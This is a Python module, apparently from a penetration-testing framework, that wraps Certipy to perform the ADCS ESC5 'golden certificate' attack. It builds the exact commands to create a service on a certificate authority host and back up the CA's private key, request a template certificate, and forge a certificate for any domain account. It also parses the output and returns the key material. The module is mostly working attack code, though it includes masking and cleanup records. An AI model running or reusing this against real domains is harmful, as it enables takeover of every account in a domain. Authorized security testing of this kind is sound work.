"""Typed wrapper around Certipy's `ca -backup` and `forge` commands: ESC5, the golden certificate.

Why this exists: with a login that is administrator on the host a certificate authority runs on,
the CA's certificate and private key can be taken, and from then on a certificate can be forged for
any account of the domain with no request to the CA at all. It is the one ADCS route that keeps
working after every template is fixed: only renewing the CA's key ends it.

THE ORDER OF ONE RUN (three commands, in the job's own workspace, which is shredded afterwards):
  1. certipy ca -ca <CA> -backup ...      the CA's certificate and private key, off the CA host
  2. certipy req -template <User> ...     a certificate of the login's own, to forge from
                                          (template=""; without one a DC now refuses the forged
                                          certificate over PKINIT: "KDC_ERR_CLIENT_NOT_TRUSTED")
  3. certipy forge -ca-pfx <the backup> -upn <account> [-template <that certificate>] -out forged.pfx
Everything here was read off the installed certipy-ad 5.1.0 (`certipy ca --help`, `certipy forge
--help`, /opt/certipy/lib/python3.13/site-packages/certipy/commands/ca.py and forge.py,
lib/certificate.py, read 2026-12-10), not from a recipe and not from memory.

WHAT THE BACKUP DOES ON THE HOST (commands/ca.py, backup()): it is code execution there, as the
service it creates. certipy connects to the service control manager, creates a service named
`Certipy` whose command is `cmd.exe /c certutil -backupkey -f -p certipy C:\\Windows\\Tasks\\Certipy
&& move /y C:\\Windows\\Tasks\\Certipy\\* C:\\Windows\\Tasks\\certipy.pfx`, starts it, reads
`certipy.pfx` back over C$ (or ADMIN$), deletes that file, then changes the service's command to
`cmd.exe /c del /f /q C:\\Windows\\Tasks\\Certipy\\* && rmdir C:\\Windows\\Tasks\\Certipy`, starts it
again and deletes the service. So the host is written to, and the plan's change record says so with
what to look for if the second start did not finish: the service, the directory, the file.

HYGIENE: both certificates are KEY MATERIAL. They leave the runner inside the job result for the
depot and nowhere else: never on a plan, never in an artifact or the evidence log (which get names
and outcomes only), and the workspace that held the files is shredded. The login (password, NT hash,
AES key or a Kerberos ticket) is revealed from the depot at run time, starred in every masked or
logged command, and passed only in the argv the runner execs (no shell).

INTERFACES VERIFIED off the installed certipy (source named above). Every line it prints starts
with a bullet (`[*]` information, `[-]` error, `[!]` warning):
  ca -backup   "[*] Creating new service for backup operation" | "[*] Creating backup" |
               "[*] Got certificate and private key" | "[*] Backed up original PFX/P12 to 'pfx.p12'"
               | "[*] Wrote certificate and private key to '<CN>.pfx'" | "[*] Cleaning up" |
               "[-] Failed to create service: ..." | "[-] Failed to connect to Service Control
               Manager Remote Protocol" | "[-] Could not find the certificate and private key.
               This most likely means that the backup failed" | "[-] Backup failed: ..."
  req          "[*] Wrote certificate and private key to 'ca_template.pfx'" | a pending request
  forge        "[*] Wrote forged certificate and private key to 'forged.pfx'" |
               "[-] Certificate forgery failed: ..."
  flags        ca: -ca, -backup, -u, -p, -hashes, -aes, -k -no-pass, -dc-ip, -target-ip, -timeout;
               req: -u, -ca, -template, -target-ip, -out, -timeout and the same auth set;
               forge: -ca-pfx, -upn, -template, -out.
Both files are written by lib/formatting.py's try_to_save_file, so the path is taken from the
tool's own line, never guessed. None of this has been compared with a real CA host's output.
"""

from __future__ import annotations

import base64
import re
from pathlib import Path

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass
from .ticketlogin import TicketLogin

ACTION_CLASS = ActionClass.intrusive   # code execution on the CA host, and a key that forges any account

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")   # structural args only; never the secret
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
# a certificate authority's name, and a template's: letters, digits, spaces and a few marks
_NAME = re.compile(r"^[A-Za-z0-9][A-Za-z0-9 ._\-]{0,63}$")
_UPN = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}@[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?"
                  r"(\.[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?)+$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"
# what the backup leaves on the host if its own clean-up did not finish, and how to remove it
HOST_WRITES = ("a service named Certipy (created, started twice, deleted by the tool)",
               "C:\\Windows\\Tasks\\Certipy (a directory the tool removes)",
               "C:\\Windows\\Tasks\\certipy.pfx (a file the tool deletes)")
HOST_CLEANUP = "on the CA host, as an administrator: sc.exe delete Certipy; rmdir /s /q C:\\Windows\\Tasks\\Certipy; del /f C:\\Windows\\Tasks\\certipy.pfx"

# -- parsing -------------------------------------------------------------------------------------
_ANSI = re.compile(r"\x1b\[[0-9;]*m")
_BULLET = re.compile(r"^\s*\[(?P<mark>[*!-])\]\s*(?P<msg>.+?)\s*$")
_WROTE = re.compile(r"Wrote (?:certificate and private key|forged certificate and private key) to '(?P<path>[^']+)'")
_CLEANING = re.compile(r"^Cleaning up$")
_PENDING = re.compile(r"Request ID is (?P<id>\d+)")


def _lines(stdout: str) -> list[tuple[str, str]]:
    out = []
    for raw in _ANSI.sub("", stdout).splitlines():
        m = _BULLET.match(raw.rstrip())
        if m:
            out.append((m.group("mark"), m.group("msg")))
    return out


def _error(stdout: str) -> str:
    """The last line certipy marked as a failure, or as a warning when none failed."""
    parsed = _lines(stdout)
    for mark, msg in reversed(parsed):
        if mark == "-":
            return msg[:400]
    for mark, msg in reversed(parsed):
        if mark == "!":
            return msg[:400]
    return "certipy printed nothing"


def file_inside(workdir: Path, shown: str) -> Path | None:
    """The file a tool's own line names, as a path inside the job's workspace, and only there: a
    line is the tool's text, and nothing it says sends the runner to read outside its workspace."""
    try:
        path = Path(shown)
        if not path.is_absolute():
            path = workdir / path
        path = path.resolve()
        root = workdir.resolve()
        if root != path and root not in path.parents:
            return None
        return path if path.is_file() else None
    except (OSError, ValueError):
        return None


def parse_backup(stdout: str) -> dict:
    """What `ca -backup` did. `key_path` is the CA's certificate and private key as the tool named
    it (KEY MATERIAL: a path inside the workspace, read by the runner and shredded with it)."""
    out: dict = {"backed_up": False, "key_path": None, "cleaned_up": False, "error": None}
    for mark, msg in _lines(stdout):
        if msg == "Cleaning up":
            out["cleaned_up"] = True
        elif (m := _WROTE.search(msg)) and "forged" not in msg:
            out.update(backed_up=True, key_path=m.group("path"))
    if not out["backed_up"]:
        out["error"] = _error(stdout)
    return out


def parse_template_request(stdout: str) -> dict:
    """What the `req` for the template certificate did."""
    out: dict = {"issued": False, "template_path": None, "pending": None, "error": None}
    for mark, msg in _lines(stdout):
        if (m := _WROTE.search(msg)):
            out.update(issued=True, template_path=m.group("path"))
        elif (m := _PENDING.search(msg)):
            out["pending"] = m.group("id")
    if not out["issued"]:
        out["error"] = _error(stdout)
        if out["pending"]:
            out["error"] += f" (the request is pending on the CA as request {out['pending']})"
    return out


def parse_forge(stdout: str) -> dict:
    """What `forge` did."""
    out: dict = {"forged": False, "forged_path": None, "error": None}
    for mark, msg in _lines(stdout):
        if (m := _WROTE.search(msg)) and "forged" in msg:
            out.update(forged=True, forged_path=m.group("path"))
    if not out["forged"]:
        out["error"] = _error(stdout)
    return out


def file_b64(path: Path | None) -> str | None:
    """A file's bytes as base64, or None: KEY MATERIAL, for the depot through the job result."""
    try:
        return base64.b64encode(path.read_bytes()).decode("ascii") if path else None
    except OSError:
        return None


# -- the request ---------------------------------------------------------------------------------
class Esc5Request(TicketLogin):
    """A runnable ESC5: the CA and the host it runs on, the login (exactly one secret), the account
    to forge a certificate for, and the template a certificate is taken on to forge from."""

    model_config = ConfigDict(extra="forbid")

    ca: str                     # -ca: the certificate authority's name
    ca_host: str                # -target-ip: where it runs; the policy target (the host is written to)
    dc_ip: str                  # -dc-ip: the domain controller's address
    domain: str
    username: str               # the login: an administrator of the CA host
    upn: str                    # -upn of forge: the account the certificate is for
    template: str = "User"      # the template the login takes its own certificate on; "" for none
    timeout: int = 10
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False

    @field_validator("ca", "template")
    @classmethod
    def _name(cls, value: str) -> str:
        value = value.strip()
        if value and not _NAME.match(value):
            raise ValueError("a certificate authority's or a template's name: letters, digits, spaces, _ - .")
        return value

    @field_validator("ca_host", "dc_ip")
    @classmethod
    def _address(cls, value: str) -> str:
        import ipaddress
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName, no spaces or control characters")
        return value

    @field_validator("upn")
    @classmethod
    def _upn(cls, value: str) -> str:
        value = value.strip().lower()
        if not _UPN.match(value):
            raise ValueError("upn: the account as user@domain")
        return value

    @field_validator("timeout")
    @classmethod
    def _timeout(cls, value: int) -> int:
        if not 1 <= value <= 120:
            raise ValueError("timeout: 1 to 120 seconds")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or re.search(r"[\x00-\x1f\x7f]", value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not re.fullmatch(r"[0-9a-f]{32}", value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not re.fullmatch(r"[0-9a-f]{32}|[0-9a-f]{64}", value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> Esc5Request:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, a Kerberos ticket (ccache_b64)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if not self.upn.endswith("@" + self.domain):
            raise ValueError("upn must be an account of that domain")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def identity(self) -> str:
        """certipy's `-u`: user@domain."""
        return self.username if "@" in self.username else f"{self.username}@{self.domain}"

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class Esc5Spec(BaseModel):
    """The persistable part: everything but the secret. Names a depot item (or a ticket with
    ticket_id); the engine reveals it at run time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    ca: str
    ca_host: str
    dc_ip: str
    domain: str
    username: str
    upn: str
    template: str = "User"
    timeout: int = 10
    credential_id: str

    _ca = field_validator("ca", "template")(Esc5Request._name.__func__)
    _addresses = field_validator("ca_host", "dc_ip")(Esc5Request._address.__func__)
    _domain = field_validator("domain")(Esc5Request._domain.__func__)
    _username = field_validator("username")(Esc5Request._username.__func__)
    _upn = field_validator("upn")(Esc5Request._upn.__func__)
    _timeout = field_validator("timeout")(Esc5Request._timeout.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> Esc5Request:
        return Esc5Request(ca=self.ca, ca_host=self.ca_host, dc_ip=self.dc_ip, domain=self.domain,
                           username=self.username, upn=self.upn, template=self.template,
                           timeout=self.timeout, **secret)


def _auth(req: Esc5Request, *, mask: bool) -> list[str]:
    argv: list[str] = []
    if req.password is not None:
        argv += ["-p", _STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-hashes", _STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aes", _STARS if mask else req.aes_key]
    else:
        argv += ["-k", "-no-pass"]
    return argv


def _guard(argv: list[str], *, exempt: set[str]) -> list[str]:
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


TEMPLATE_BASE = "ca_template"   # the login's own certificate lands at <this>.pfx
FORGED_OUT = "forged.pfx"


def build_backup_argv(req: Esc5Request, *, mask: bool = False) -> list[str]:
    """The exact `certipy ca -backup` argument vector. Step 1."""
    argv = ["certipy", "ca", "-ca", req.ca, "-backup", "-u", req.identity(),
            "-dc-ip", req.dc_ip, "-target-ip", req.ca_host, "-timeout", str(req.timeout), *_auth(req, mask=mask)]
    return _guard(argv, exempt={req.password, req.aes_key, req._hashes() if req.nt_hash else None,
                                _STARS, req.ca, req.identity()} - {None})


def build_template_argv(req: Esc5Request, *, mask: bool = False) -> list[str]:
    """The exact `certipy req` argument vector for the login's own certificate. Step 2."""
    argv = ["certipy", "req", "-u", req.identity(), "-dc-ip", req.dc_ip, "-ca", req.ca,
            "-template", req.template, "-target-ip", req.ca_host, "-out", TEMPLATE_BASE,
            "-timeout", str(req.timeout), *_auth(req, mask=mask)]
    return _guard(argv, exempt={req.password, req.aes_key, req._hashes() if req.nt_hash else None,
                                _STARS, req.ca, req.template, req.identity()} - {None})


def build_forge_argv(key_path: str, req: Esc5Request, *, template_path: str | None = None) -> list[str]:
    """The exact `certipy forge` argument vector. Step 3; offline, so no login and no mask."""
    argv = ["certipy", "forge", "-ca-pfx", key_path, "-upn", req.upn]
    if template_path:
        argv += ["-template", template_path]
    argv += ["-out", FORGED_OUT]
    return _guard(argv, exempt={key_path, template_path, req.upn} - {None})


def render_command(req: Esc5Request) -> str:
    """The masked command line of the first step for the operator to run by hand. The two that
    follow need the file it writes, so they are in the plan's note, not here."""
    return " ".join(build_backup_argv(req, mask=True))


def host_change_record(req: Esc5Request, cleaned_up: bool) -> dict:
    """The fields for the ledger: what the backup does on the CA host, and what removes what is
    left if its own clean-up did not finish. Metadata only."""
    return {"kind": "ca_backup_service", "object": req.ca_host,
            "value": "; ".join(HOST_WRITES), "revert_hint": HOST_CLEANUP,
            "reverted": bool(cleaned_up)}
